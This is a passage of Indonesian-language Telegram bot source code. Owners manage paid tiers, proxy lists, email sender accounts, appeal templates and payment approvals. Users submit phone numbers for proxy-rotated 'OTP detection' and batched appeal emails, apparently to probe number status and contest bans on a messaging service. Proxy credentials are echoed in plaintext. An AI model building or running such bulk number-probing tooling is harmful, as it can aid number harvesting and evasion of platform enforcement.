            const db=getDB(); if(!db.config.tiers[tier]||!Number.isInteger(max)||max<1||max>10000||!Number.isFinite(delay)||delay<0||delay>86400) return ctx.reply('Data tidak valid. Tier harus ada, max batch 1–10000, jeda 0–86400 detik.');
            db.config.tiers[tier].maxBatch=max; db.config.tiers[tier].cooldownSeconds=delay; saveDB(db); delete ownerState[ctx.from.id];
            return ctx.reply(`✅ ${tier}: max batch ${max}, jeda ${delay} detik.`,{...Markup.inlineKeyboard([[Markup.button.callback('💎 Kembali','owner_tier_menu')]])});
        }
        if (state === 'TIER_PRICE') {
            const [tierRaw,daysRaw,priceRaw]=text.split(',').map(x=>x.trim()); const tier=String(tierRaw||'').toUpperCase(), days=Number(daysRaw), price=Number(priceRaw);
            const db=getDB(); if(!db.config.tiers[tier]||tier==='FREE'||!Number.isInteger(days)||days<1||days>3650||!Number.isSafeInteger(price)||price<1) return ctx.reply('Data tidak valid. Contoh: VIP, 30, 50000');
            db.config.tiers[tier].prices=db.config.tiers[tier].prices||{}; db.config.tiers[tier].prices[days]=price; saveDB(db); delete ownerState[ctx.from.id];
            return ctx.reply(`✅ Harga ${tier} ${days} hari diatur Rp${price.toLocaleString('id-ID')}.`,{...Markup.inlineKeyboard([[Markup.button.callback('💎 Kembali','owner_tier_menu')]])});
        }
        if (state === 'TIER_ADD') {
            const [nameRaw,maxRaw,delayRaw]=text.split(',').map(x=>x.trim()); const name=String(nameRaw||'').toUpperCase(), max=Number(maxRaw), delay=Number(delayRaw);
            const db=getDB(); if(!/^[A-Z0-9_]{2,16}$/.test(name)||['ADMIN','FREE','VIP','VVIP'].includes(name)||db.config.tiers[name]||!Number.isInteger(max)||max<1||max>10000||!Number.isFinite(delay)||delay<0||delay>86400) return ctx.reply('Tier tidak valid/duplikat. Format: PREMIUM, 200, 15');
            db.config.tiers[name]={maxBatch:max,cooldownSeconds:delay,prices:{}}; saveDB(db); delete ownerState[ctx.from.id];
            return ctx.reply(`✅ Tier ${name} berhasil dibuat. Atur harganya melalui menu Ubah Harga Upgrade.`,{...Markup.inlineKeyboard([[Markup.button.callback('💎 Kembali','owner_tier_menu')]])});
        }
        if (state === 'PAYMENT_ADD') {
            const [nameRaw,...detailParts]=text.split(','); const name=String(nameRaw||'').trim(), detail=detailParts.join(',').trim();
            if(name.length<2||name.length>30||detail.length<3||detail.length>300) return ctx.reply('Format tidak valid. Contoh: DANA, 081234567890 a.n. Nama Pemilik');
            const db=getDB(); db.config.payment_methods=db.config.payment_methods||[]; db.config.payment_methods.push({name,detail,addedAt:new Date().toISOString()}); saveDB(db); delete ownerState[ctx.from.id];
            return ctx.reply(`✅ Metode ${esc(name)} berhasil ditambahkan. Detail: ${esc(detail)}.`,{parse_mode:'HTML',...Markup.inlineKeyboard([[Markup.button.callback('💎 Kembali','owner_tier_menu')]])});
        }

        if (state === 'ADMIN_ADD') {
            if (!isSuperOwner(ctx.from.id)) {
                delete ownerState[ctx.from.id];
                return ctx.reply('❌ Hanya Owner Utama yang dapat menambahkan admin.');
            }
            const adminId = text.replace(/^@/, '');
            if (!/^\d{5,20}$/.test(adminId)) {
                return ctx.reply('❌ User ID tidak valid. Kirim ID Telegram berupa angka (5–20 digit), atau ketik batal.');
            }
            if (isSuperOwner(adminId)) {
                delete ownerState[ctx.from.id];
                return ctx.reply('ℹ️ ID tersebut sudah terdaftar sebagai Owner Utama.');
            }
            const db = getDB();
            if (!db.config || typeof db.config !== 'object') db.config = {};
            if (!Array.isArray(db.config.admin_ids)) db.config.admin_ids = [];
            if (db.config.admin_ids.map(String).includes(adminId)) {
                delete ownerState[ctx.from.id];
                return ctx.reply('ℹ️ User tersebut sudah menjadi admin.');
            }
            db.config.admin_ids.push(adminId);
            if (!db.users[adminId]) {
                db.users[adminId] = { id: adminId, name: 'Admin', tier: 'ADMIN', deteksi: 0, today: 0, joinedAt: new Date().toISOString() };
                db.stats.total_user = (Number(db.stats.total_user) || 0) + 1;
            } else {
                db.users[adminId].tier = 'ADMIN';
                db.users[adminId].expiredAt = null;
            }
            if (!saveDB(db)) return ctx.reply('❌ Gagal menyimpan database. Coba lagi.');
            delete ownerState[ctx.from.id];
            delete tempProxyData[ctx.from.id];
            bot.telegram.sendMessage(adminId, '✅ Anda telah ditambahkan sebagai admin bot. Ketik /start untuk membuka panel admin.').catch(() => {});
            return ctx.reply(`✅ Admin <code>${adminId}</code> berhasil ditambahkan.`, {
                parse_mode: 'HTML',
                ...Markup.inlineKeyboard([[Markup.button.callback('👥 Kembali ke Manajemen Admin', 'owner_admin_management')]])
            });
        }

        if (state === 'EMAIL_APP_PASSWORD_EMAIL') {
            const email = text.toLowerCase();
            if (!validasiAlamatEmail(email)) return ctx.reply('Format email tidak valid.');
            const db = getDB();
            if (!db.config.email_senders.includes(email)) return ctx.reply('Email tersebut belum ada di daftar email pengirim. Tambahkan email pengirim terlebih dahulu.');
            tempProxyData[ctx.from.id] = { emailAppPasswordFor: email };
            ownerState[ctx.from.id] = 'EMAIL_APP_PASSWORD_VALUE';
            return ctx.reply('Sekarang kirim App Password untuk akun tersebut. Jangan kirim password akun Google biasa. Pesan ini akan coba dihapus otomatis setelah diterima.', MENU_CANCEL_ONLY);
        }
        if (state === 'EMAIL_APP_PASSWORD_VALUE') {
            const password = text.replace(/\s+/g, '');
            if (password.length < 12 || password.length > 64) return ctx.reply('Format App Password tidak sesuai. Periksa kembali lalu kirim ulang, atau ketik batal.');
            try {
                const tempData = tempProxyData[ctx.from.id] || {};
                const email = tempData.emailAppPasswordFor;
                if (!email) throw new Error('Alamat email tidak ditemukan.');
                const db = getDB();
                if (!Array.isArray(db.config.email_app_passwords)) db.config.email_app_passwords = [];
                const encrypted = enkripsiAppPassword(password);
                const index = db.config.email_app_passwords.findIndex(item => item.email === email);
                const record = { email, ...encrypted, updatedAt: new Date().toISOString() };
                if (index >= 0) db.config.email_app_passwords[index] = record;
                else db.config.email_app_passwords.push(record);
                if (!saveDB(db)) throw new Error('Gagal menyimpan database.');
                delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
                try { await ctx.deleteMessage(); } catch (_) {}
                return ctx.reply(`✅ App Password untuk <code>${esc(email)}</code> berhasil disimpan dalam bentuk terenkripsi.`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('🔐 Lihat Status Password', 'owner_email_app_password')]]) });
            } catch (err) {
                console.error('Simpan App Password gagal:', err.message);
                return ctx.reply('❌ Gagal menyimpan App Password. Pastikan file penyimpanan dapat ditulis.');
            }
        }

        if (state === 'EMAIL_SENDER_ADD' || state === 'EMAIL_RECIPIENT_ADD') {
            const email = text.toLowerCase();
            if (!validasiAlamatEmail(email)) return ctx.reply('Format email tidak valid. Contoh: nama@example.com');
            const db = getDB();
            const key = state === 'EMAIL_SENDER_ADD' ? 'email_senders' : 'email_recipients';
            if (!Array.isArray(db.config[key])) db.config[key] = [];
            if (db.config[key].includes(email)) return ctx.reply('Alamat email tersebut sudah terdaftar.');
            if (db.config[key].length >= 30) return ctx.reply('Maksimal 30 alamat email per daftar.');
            db.config[key].push(email);
            if (!saveDB(db)) return ctx.reply('Gagal menyimpan ke database.json.');
            delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
            const label = key === 'email_senders' ? 'pengirim' : 'tujuan';
            return ctx.reply(`✅ Email ${label} <code>${esc(email)}</code> berhasil ditambahkan.`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('📧 Kembali ke Manajemen Email', 'owner_email_management')]]) });
        }

        if (state === 'EMAIL_TEMPLATE_NAME') {
            if (text.length < 2 || text.length > 40) return ctx.reply('Nama template harus 2–40 karakter.');
            temp.name = text; tempProxyData[ctx.from.id] = temp; ownerState[ctx.from.id] = 'EMAIL_TEMPLATE_BODY';
            return ctx.reply(`Kirim isi template. Gunakan {nomor} sebagai placeholder nomor.`, { parse_mode: 'HTML' });
        }
        if (state === 'EMAIL_TEMPLATE_BODY') {
            if (text.length < 20 || text.length > 3500) return ctx.reply('Isi template harus 20–3500 karakter.');
            const db = getDB();
            if (!Array.isArray(db.config.email_templates)) db.config.email_templates = [];
            db.config.email_templates.push({ name: temp.name, body: text }); saveDB(db);
            delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
            return ctx.reply(`✅ Template <b>${esc(temp.name)}</b> berhasil ditambahkan.`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('📄 Daftar Template', 'owner_email_templates')]]) });
        }

        if (state === 'PROXY_BATCH') {
            const baris = text.split('\n').map(s => s.trim()).filter(Boolean);
            const sukses = [], gagal = [];
            for (const line of baris) {
                const parts = line.split(':');
                if (parts.length < 4) { gagal.push(line); continue; }
                const host = parts[0].trim(), portStr = parts[1].trim(), user = parts[2].trim(), pass = parts.slice(3).join(':').trim();
                const portNum = parseInt(portStr, 10);
                if (host.length < 3 || /\s/.test(host) || isNaN(portNum) || portNum < 1 || portNum > 65535 || !user || !pass) { gagal.push(line); continue; }
                sukses.push({ host, port: String(portNum), user, pass });
            }
            if (sukses.length === 0) {
                return ctx.reply(`⚠️ <b>${tb('TIDAK ADA PROXY VALID')}</b>\n\n<blockquote>${tb('Format wajib')} <code>host:port:user:pass</code>\n${tb('Port 1-65535, host tanpa spasi.')}\n\n${tb('Contoh')}: <code>gw.dataimpulse.com:823:user:pass</code></blockquote>`, { parse_mode: 'HTML' });
            }
            const db = getDB();
            if (!Array.isArray(db.config.proxies)) db.config.proxies = [];
            const tersimpan = sukses.map((p) => {
                const newProxy = { id: Date.now().toString() + '_' + Math.random().toString(36).slice(2, 6), host: p.host, port: p.port, user: p.user, pass: p.pass, status: 'unknown', addedAt: new Date().toISOString() };
                db.config.proxies.push(newProxy);
                return newProxy;
            });
            const ok = saveDB(db);
            if (!ok) return ctx.reply(`❌ <b>${tb('GAGAL MENYIMPAN PROXY')}</b>\n\n<blockquote>${tb('Cek permission database.json.')}</blockquote>`, { parse_mode: 'HTML' });
            delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
            let isi = tersimpan.map((p, i) => `${i + 1}. <code>${p.host}:${p.port}:${p.user}:${p.pass}</code> [ID: <code>${p.id}</code>]`).join('\n');
            if (gagal.length > 0) isi += `\n\n${tb('Gagal')} (${gagal.length}):\n${gagal.map(g => `❌ <code>${esc(g)}</code>`).join('\n')}`;
            return ctx.reply(`✅ <b>${tb('PROXY BERHASIL DITAMBAHKAN')} (${tersimpan.length})</b>\n\n<blockquote>${isi}\n\n${tb('Total Proxy')}: <b>${db.config.proxies.length}</b></blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali ke Panel Proxy')}`, "owner_menu_proxy")]]) });
        }

        if (state === 'AWAITING_BROADCAST') {
            delete ownerState[ctx.from.id];
            const db = getDB();
            let success = 0, failed = 0;
            const loading = await ctx.reply(`⏳ ${tb('Mengirim broadcast...')}`);
            for (const uid of Object.keys(db.users)) {
                try { await bot.telegram.copyMessage(uid, ctx.chat.id, ctx.message.message_id); success++; }
                catch (e) { failed++; }
                await jeda(50);
            }
            await ctx.telegram.editMessageText(ctx.chat.id, loading.message_id, null, `✅ <b>${tb('Broadcast Selesai')}</b>\n\n<blockquote>${tb('Berhasil')}: ${success}\n${tb('Gagal')}: ${failed}</blockquote>`, { parse_mode: 'HTML' }).catch(() => {});
            return;
        }

        if (state === 'AWAITING_BCP') {
            delete ownerState[ctx.from.id];
            const db = getDB();
            let success = 0, failed = 0;
            const loading = await ctx.reply(`⏳ ${tb('Mengirim BCP...')}`);
            for (const uid of Object.keys(db.users)) {
                try {
                    const msg = await bot.telegram.copyMessage(uid, ctx.chat.id, ctx.message.message_id);
                    await bot.telegram.pinChatMessage(uid, msg.message_id).catch(() => {});
                    success++;
                } catch (e) { failed++; }
                await jeda(50);
            }
            await ctx.telegram.editMessageText(ctx.chat.id, loading.message_id, null, `✅ <b>${tb('BCP Selesai')}</b>\n\n<blockquote>${tb('Berhasil')}: ${success}\n${tb('Gagal')}: ${failed}</blockquote>`, { parse_mode: 'HTML' }).catch(() => {});
            return;
        }
    }

    const normalized = normalisasiTeks(rawText).trim();
    const upperNorm = normalized.toUpperCase();

    if (upperNorm.startsWith('/')) return next();

    const emailFlow = bandingEmailState[ctx.from.id];
    if (emailFlow && emailFlow.step === 'numbers' && ['batal', '❌ batal', '/cancel'].includes(rawText.trim().toLowerCase())) {
        delete bandingEmailState[ctx.from.id];
        return ctx.reply(tb('Proses banding email dibatalkan.'), MENU_UTAMA);
    }
    if (emailFlow && emailFlow.step === 'numbers') {

        const lines = rawText.split(/\r?\n/).map(line => line.trim()).filter(Boolean);
        const parsed = [];
        const invalid = [];
        for (const line of lines) {
            const match = line.match(/^(\+?\d{8,15})(?:\s+.*)?$/);
            if (!match) { invalid.push(line); continue; }
            const digits = match[1].replace(/\D/g, '');
            parsed.push({ number: `+${digits}` });
        }
        const unique = [...new Map(parsed.map(item => [item.number, item])).values()];
        if (invalid.length || !unique.length) {
            return ctx.reply(`⚠️ Format daftar belum valid. Pastikan setiap baris diawali nomor telepon 8–15 digit. Contoh: <code>+9647511226005 (Low) · Mar 2019</code>`, { parse_mode: 'HTML' });
        }
        if (unique.length > 10) return ctx.reply('⚠️ Maksimal 10 nomor per pengajuan. Kurangi jumlah baris lalu kirim ulang.');
        const db = getDB();
        const templates = Array.isArray(db.config.email_templates) ? db.config.email_templates : [];
        if (!templates.length) return ctx.reply('⚠️ Metode banding belum tersedia. Hubungi admin.', MENU_UTAMA);
        emailFlow.numbers = unique;
        emailFlow.step = 'method';
        const preview = unique.map((item, index) => `${index + 1}. <code>${esc(item.number)}</code>`).join('\n');
        const rows = templates.map((template, index) => [
            Markup.button.callback(`📧 ${String(template.name || `Metode ${index + 1}`).slice(0, 45)}`, `email_method_${index}`)
        ]);
        rows.push([Markup.button.callback('❌ Batal', 'email_draft_cancel')]);
        return ctx.reply(`📨 <b>PILIH METODE BANDING</b>\n\n<blockquote>Daftar nomor:\n${preview}\n\nJumlah nomor: ${unique.length}\nSatu email akan berisi seluruh nomor di atas.</blockquote>\n\nPastikan semua nomor milikmu atau kamu berwenang mengajukan peninjauan.`, { parse_mode: 'HTML', ...Markup.inlineKeyboard(rows) });
    }

    if (/DETEKSI$/.test(upperNorm) || upperNorm === 'DETEKSI' || upperNorm.includes('🔍')) {
        if (!isOwner) {}
        const db = getDB();
        const userId = userIdStr;
        const tier = resolveUserTier(userId, db);
        const user = db.users[userId] || { tier: 'FREE' };
        const tierLabel = getTierLabel(tier);
        let statusLine = '';
        if (tier === 'ADMIN') {
            statusLine = `> ${tb('Status')}: ADMIN ∞ ${tb('Unlimited')}`;
        } else if (tier !== 'FREE') {
            const exp = user.expiredAt ? new Date(user.expiredAt).toLocaleString('id-ID') : 'Permanen';
            statusLine = `> ${tb('Status')}: ${tierLabel} (${tb('Aktif s/d')} ${exp})`;
        } else {
            const today = new Date().toISOString().split('T')[0];
            const todayCount = user.lastDetectDate === today ? (user.detectToday || 0) : 0;
            statusLine = db.config.freeDailyLimitEnabled ? `> ${tb('Sisa Kuota Gratis')}: ${Math.max(0, Number(db.config.freeDailyLimit || 0) - todayCount)} / ${Number(db.config.freeDailyLimit || 0)} ${tb('hari ini')}` : `> ${tb('Limit harian')}: Nonaktif (Unlimited)`;
        }
        return ctx.reply(`🔍 <b>${tb('DETEKSI OTP')} (${tierLabel})</b>\n\n<blockquote>${statusLine}\n${tb('Silahkan kirim nomor yang ingin di detek otp contoh:\n+628XXXXX\nAtau bisa langsung kirim nomor sekaligus contoh\n+628XXXXX\n+226790XXXX')}</blockquote>`, {
            parse_mode: 'HTML',
            ...Markup.inlineKeyboard([
                [Markup.button.callback(`❌ ${tb('Batal')}`, "cancel_detek")]
            ])
        });
    }

    if (upperNorm.includes('BANDING VIA EMAIL') || upperNorm.includes('✉️')) {
        return ctx.reply(`✉️ <b>${tb('Pilih metode')}</b>\n\n<blockquote>${tb('Kirim satu atau beberapa nomor (satu per baris), lalu pilih metode untuk membuat satu pengajuan email.')}</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback('✉️ Banding via Email', 'email_draft_start')], [Markup.button.callback('🔍 Kembali ke Deteksi', 'cancel_detek')]]) });
    }

    if (upperNorm.includes('BELI TIER') || upperNorm.includes('💎')) {
        const db = getDB();
        if (!db.config.upgradeEnabled && !isOwner(ctx.from.id)) return ctx.reply('🔒 Fitur upgrade tier sedang ditutup oleh Admin. Silakan coba lagi nanti.', MENU_UTAMA);
        const rows = [];
        for (const [tierName, cfg] of Object.entries(db.config.tiers || {})) {
            if (tierName === 'FREE' || tierName === 'ADMIN') continue;
            for (const [days, price] of Object.entries(cfg.prices || {})) {
                rows.push([Markup.button.callback(`${tierName} ${days} hari · Rp${Number(price).toLocaleString('id-ID')}`, `trx_${tierName}_${days}_${price}`)]);
            }
        }
        rows.push([Markup.button.callback(`🏠 ${tb('Kembali ke Menu')}`, 'back_to_menu')]);
        return ctx.reply(`<b>💎 PILIH PAKET UPGRADE</b>\n\nHarga dan tier dikelola admin. Pembayaran diverifikasi manual oleh admin.`, { parse_mode:'HTML', ...Markup.inlineKeyboard(rows) });
    }

    if (upperNorm.includes('TRAFFIC') || upperNorm.includes('🏆')) {
        const db = getDB();
        const lb = Object.entries(db.users).map(([id, d]) => ({ name: d.name || `User_${id.substring(0, 5)}`, id, total: d.deteksi || 0, today: d.today || 0 })).sort((a, b) => b.total - a.total);
        let text = `🏆 <b>${tb('TRAFFIC DETEKSI')}</b>\n━━━━━━━━━━━━━━━\n\n`;
        if (lb.length === 0) text += `<blockquote>${tb('Belum ada data deteksi.')}</blockquote>`;
        else lb.slice(0, 10).forEach((u, i) => { text += `<blockquote>${i + 1}. <b>${u.name}</b> (<code>${u.id}</code>)\n${tb('Total')}: ${u.total} | ${tb('Hari ini')}: ${u.today}</blockquote>\n`; });
        return ctx.reply(text, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🏠 ${tb('Kembali ke Menu')}`, "back_to_menu")]]) });
    }

    if (upperNorm.includes('REFERRAL') || upperNorm.includes('🔗')) {
        return ctx.reply(`🔗 <b>${tb('Link Referral Anda')}</b>\n\n<blockquote>${tb('Setiap 1 user join via link Anda = 150 Poin. Terkumpul 150 Poin bisa ditukar 10x kuota deteksi.')}</blockquote>\n\n<code>https://t.me/${BOT_USERNAME}?start=ref_${ctx.from.id}</code>`, { parse_mode: 'HTML' });
    }

    if (upperNorm === 'PANEL OWNER' || upperNorm.includes('⚙️ PANEL OWNER')) {
        if (!isOwner(ctx.from.id)) return;
        delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
        return ctx.reply(`<b>⚙️ ${tb('PANEL OWNER')}</b>\n\n<blockquote>${tb('Silakan pilih menu manajemen di bawah ini:')}</blockquote>`, {
            parse_mode: 'HTML',
            ...Markup.inlineKeyboard([
                [Markup.button.callback(`🌐 ${tb('Manajemen Proxy')}`, "owner_menu_proxy")],
                [Markup.button.callback(`📢 ${tb('Manajemen Grup')}`, "owner_menu_group")],
            [Markup.button.callback('💎 Manajemen Tier & User', 'owner_tier_menu')],
            [Markup.button.callback('🌐 IP MONITOR', 'owner_ip_monitor')],
            [Markup.button.callback('📥 IMPORT IP', 'owner_import_ip')],
            [Markup.button.callback(`🔄 ${tb('Restart Bot')}`, "owner_restart_confirm")],
                [Markup.button.callback(`📢 ${tb('Broadcast Pesan')}`, "owner_broadcast")],
                [Markup.button.callback(`📌 ${tb('Pin Pesan (BCP)')}`, "owner_bcp")]
            ])
        });
    }

    if (normalized === '❌ Batal' || normalized === 'Batal' || normalized === 'batal') {
        if (modeDetekUser[ctx.from.id]) {
            delete modeDetekUser[ctx.from.id];
            return ctx.reply(tb('Dibatalkan.'), MENU_UTAMA);
        }
        return next();
    }

    const numbers = rawText.match(/\+?\d{8,15}/g);
    if (!numbers || numbers.length === 0) return next();

    if (busyUsers.has(userIdStr)) return ctx.reply(`⏳ ${tb('Proses deteksi sebelumnya masih berjalan. Mohon tunggu.')}`);

    busyUsers.add(userIdStr);
    const isProxyMode = modeDetekUser[ctx.from.id] !== 'server';
    delete modeDetekUser[ctx.from.id];

    void jalankanDetek(ctx, numbers, isProxyMode)
        .catch(async (err) => {
            console.error(`[DETEKSI] Gagal untuk user ${userIdStr}:`, err);
            try {
                await ctx.telegram.sendMessage(
                    ctx.chat.id,
                    '❌ Terjadi kesalahan saat menjalankan deteksi. Silakan coba lagi.'
                );
            } catch (sendErr) {
                console.error('[DETEKSI] Gagal mengirim notifikasi error:', sendErr);
            }
        })
        .finally(() => {
            busyUsers.delete(userIdStr);
            console.log(`[DETEKSI] Lock user ${userIdStr} dilepas.`);
        });

    return;
});

bot.on('new_chat_members', async (ctx) => {
    const db = getDB();
    if (!db.config.welcome_enabled) return;
    const isVerificationGroup = Array.isArray(db.config.verification_group_ids) && db.config.verification_group_ids.includes(ctx.chat.id);
    if (!isVerificationGroup) return;
    for (const member of ctx.message.new_chat_members) {
        if (member.is_bot) continue;
        const displayName = member.first_name || member.username || 'User';
        const chatTitle = ctx.chat.title || 'Grup';
        const textWelcome = `<b>${tb('WELCOME TO THE GROUP')}</b>\n\n<blockquote>${tb('Halo')} <b>${esc(displayName)}</b>! 👋\n\n${tb('Selamat datang di')} <b>${esc(chatTitle)}</b>.\n\n${tb('Jangan lupa baca rules grup ya!')}</blockquote>`;
        const inlineButtons = Markup.inlineKeyboard([[Markup.button.url("🤖 Buka Bot", `https://t.me/${BOT_USERNAME}`)]]);
        await ctx.reply(textWelcome, { parse_mode: 'HTML', ...inlineButtons }).catch(() => {});
    }
});

bot.on(['photo', 'document'], async (ctx) => {
    const owner = isOwner(ctx.from.id);
    const replyTo = ctx.message.reply_to_message;

    if (owner && ctx.message.photo && /^\/setpayment\s+(.+)$/i.test((ctx.message.caption || '').trim())) {
        const methodName = ctx.message.caption.trim().replace(/^\/setpayment\s+/i, '').trim().toLowerCase();
        const db = getDB(); const method = (db.config.payment_methods || []).find(m => String(m.name).toLowerCase() === methodName);
        if (!method) return ctx.reply('❌ Metode tidak ditemukan. Tambahkan dulu melalui Manajemen Tier.');
        method.fileId = ctx.message.photo[ctx.message.photo.length - 1].file_id; saveDB(db);
        return ctx.reply(`✅ Gambar pembayaran untuk ${esc(method.name)} berhasil disimpan.`, { parse_mode:'HTML' });
    }

    if (owner && ctx.message.photo && /^\/setbanner(?:@\w+)?$/i.test((ctx.message.caption || '').trim())) {
        const db = getDB();
        if (!db.config || typeof db.config !== 'object') db.config = {};
        db.config.menu_banner_file_id = ctx.message.photo[ctx.message.photo.length - 1].file_id;
        if (!saveDB(db)) return ctx.reply('❌ Gagal menyimpan banner. Silakan coba lagi.');
        return ctx.reply('✅ <b>BANNER MENU BERHASIL DIPERBARUI</b>\n\nBanner akan tampil di atas teks menu setiap user membuka /start.', { parse_mode: 'HTML' });
    }

    if (owner && replyTo && pendingOwnerReplyMap[replyTo.message_id]) {
        const { trxId, userId } = pendingOwnerReplyMap[replyTo.message_id];
        try {
            if (ctx.message.photo) {
                const fileId = ctx.message.photo[ctx.message.photo.length - 1].file_id;
                await bot.telegram.sendPhoto(userId, fileId, { caption: `📸 <b>QRIS UNTUK INVOICE ${trxId}</b>\n\n<blockquote>Silakan lakukan pembayaran, lalu kirim foto bukti transfer.</blockquote>`, parse_mode: 'HTML' }).catch(() => {});
            } else if (ctx.message.document) {
                const fileId = ctx.message.document.file_id;
                await bot.telegram.sendDocument(userId, fileId, { caption: `📸 <b>QRIS UNTUK INVOICE ${trxId}</b>\n\n<blockquote>Silakan lakukan pembayaran, lalu kirim foto bukti transfer.</blockquote>`, parse_mode: 'HTML' }).catch(() => {});
            }
            const pending = getPending();
            if (pending[trxId]) { pending[trxId].status = 'WAITING_PAYMENT'; savePending(pending); }
            await ctx.reply(`✅ QRIS untuk invoice <code>${trxId}</code> berhasil dikirim ke user.`, { parse_mode: 'HTML' });
            await kirimNotifGrup(`📤 <b>QRIS DIKIRIM</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nUser ID: <code>${userId}</code>\nStatus: Menunggu pembayaran</blockquote>`);
        } catch (err) {}
        delete pendingOwnerReplyMap[replyTo.message_id];
        return;
    }

    if (owner) return;

    const pending = getPending();
    const activeTrx = Object.entries(pending).find(([_, t]) => String(t.userId) === String(ctx.from.id) && (t.status === 'WAITING_QR' || t.status === 'WAITING_PAYMENT'));
    if (!activeTrx) return;

    const [trxId, trx] = activeTrx;
    let fileId = null, fileType = null;
    if (ctx.message.photo) { fileId = ctx.message.photo[ctx.message.photo.length - 1].file_id; fileType = 'photo'; }
    else if (ctx.message.document && ctx.message.document.mime_type && ctx.message.document.mime_type.startsWith('image/')) { fileId = ctx.message.document.file_id; fileType = 'document'; }
    if (!fileId) return;

    const captionOwner = `<b>🧾 BUKTI PEMBAYARAN MASUK</b>\n\n<blockquote>ID: <code>${trxId}</code>\n👤 Nama: ${ctx.from.first_name}\n🆔 User ID: <code>${ctx.from.id}</code>\n📦 Paket: ${trx.tier} (${trx.days} Hari)\n💵 Harga: <b>Rp${Number(trx.price).toLocaleString('id-ID')}</b></blockquote>`;
    const ownerButtons = Markup.inlineKeyboard([
        [Markup.button.callback("✅ SETUJUI", `owner_acc_${trxId}`), Markup.button.callback("❌ TOLAK", `owner_rej_${trxId}`)],
        [Markup.button.url("🤖 Buka Bot", `https://t.me/${BOT_USERNAME}`)]
    ]);
    try {
        for (const adminId of OWNER_IDS) {
            if (fileType === 'photo') await bot.telegram.sendPhoto(adminId, fileId, { caption: captionOwner, parse_mode: 'HTML', ...ownerButtons });
            else await bot.telegram.sendDocument(adminId, fileId, { caption: captionOwner, parse_mode: 'HTML', ...ownerButtons });
        }
    } catch (err) {}

    trx.status = 'PAYMENT_PROOF_RECEIVED';
    pending[trxId] = trx;
    savePending(pending);
    await kirimNotifGrup(`💳 <b>BUKTI PEMBAYARAN MASUK</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nUser: ${esc(ctx.from.first_name || 'User')}\nUser ID: <code>${ctx.from.id}</code>\nPaket: ${trx.tier} (${trx.days} hari)\nHarga: Rp${Number(trx.price).toLocaleString('id-ID')}\nStatus: Menunggu verifikasi</blockquote>`);
    await ctx.reply(`✅ <b>BUKTI PEMBAYARAN DITERIMA</b>\n\n<blockquote>Untuk invoice <code>${trxId}</code>. Admin akan memverifikasi segera.</blockquote>`, { parse_mode: 'HTML' });
});

bot.action(/^owner_acc_(.+)$/, async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    const trxId = ctx.match[1];
    const pending = getPending(); const trx = pending[trxId];
    if (!trx) return safeAnswer(ctx, "❌ Invoice tidak ditemukan.", { show_alert: true });
    if (trx.status === 'APPROVED') return safeAnswer(ctx, "⚠️ Sudah disetujui.", { show_alert: true });

    const db = getDB();
    const userId = String(trx.userId);
    if (!db.users[userId]) db.users[userId] = { name: trx.name || 'User', tier: 'FREE', deteksi: 0, today: 0, joinedAt: new Date() };
    const tierTarget = (db.config.tiers && db.config.tiers[trx.tier] && trx.tier !== 'FREE') ? trx.tier : (trx.tier === 'VVIP' ? 'VVIP' : 'VIP');
    const expiredAt = new Date(Date.now() + (Number(trx.days) || 1) * 24 * 60 * 60 * 1000);
    db.users[userId].tier = tierTarget;
    db.users[userId].expiredAt = expiredAt.toISOString();
    if (tierTarget === 'VVIP') db.stats.super = (Number(db.stats.super) || 0) + 1;
    else if (tierTarget === 'VIP') db.stats.premium = (Number(db.stats.premium) || 0) + 1;
    db.stats.revenue = (Number(db.stats.revenue) || 0) + Number(trx.price || 0);
    db.stats.trx = (Number(db.stats.trx) || 0) + 1;
    saveDB(db);

    trx.status = 'APPROVED'; pending[trxId] = trx; savePending(pending);
    await kirimNotifGrup(`✅ <b>TRANSAKSI DISETUJUI</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nUser: ${esc(trx.name || 'User')}\nUser ID: <code>${userId}</code>\nTier: <b>${tierTarget}</b> (${trx.days} hari)\nHarga: Rp${Number(trx.price).toLocaleString('id-ID')}</blockquote>`);

    bot.telegram.sendMessage(userId, `✅ <b>PEMBAYARAN SUKSES</b>\n\n<blockquote>Tier: ${tierTarget} ${trx.days} Hari\nMasa aktif: <b>${expiredAt.toLocaleString('id-ID')}</b></blockquote>`, { parse_mode: 'HTML' }).catch(() => {});

    await ctx.editMessageCaption(`<b>✅ TRANSAKSI DISETUJUI</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nUser: ${trx.name}\nPaket: ${tierTarget} (${trx.days} Hari)\nHarga: Rp${Number(trx.price).toLocaleString('id-ID')}</blockquote>`, { parse_mode: 'HTML' }).catch(() => {});
    await safeAnswer(ctx, "✅ Disetujui.");
});

bot.action(/^owner_rej_(.+)$/, async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    const trxId = ctx.match[1];
    const pending = getPending(); const trx = pending[trxId];
    if (!trx) return safeAnswer(ctx, "❌ Invoice tidak ditemukan.", { show_alert: true });

    trx.status = 'REJECTED'; pending[trxId] = trx; savePending(pending);
    await kirimNotifGrup(`❌ <b>TRANSAKSI DITOLAK</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nUser: ${esc(trx.name || 'User')}\nUser ID: <code>${trx.userId}</code>\nPaket: ${trx.tier} (${trx.days} hari)</blockquote>`);

